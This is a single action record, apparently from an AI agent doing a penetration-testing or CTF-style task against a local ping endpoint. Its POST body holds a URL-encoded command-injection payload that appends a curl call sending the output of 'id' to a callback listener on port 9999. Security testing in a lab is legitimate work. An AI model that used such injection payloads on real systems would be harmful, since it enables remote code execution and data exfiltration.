# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s server time (curl to localhost is fast); check /tmp/callback_capture.txt for received request","directly_call_identifier":"http_callback_curl_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=localhost%3B+curl+http%3A%2F%2F127.0.0.1%3A9999%2F%24%28id%7Cbase64%7Ctr+-d+%27%5Cn%27%29%3B","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32808/ping"}}
```

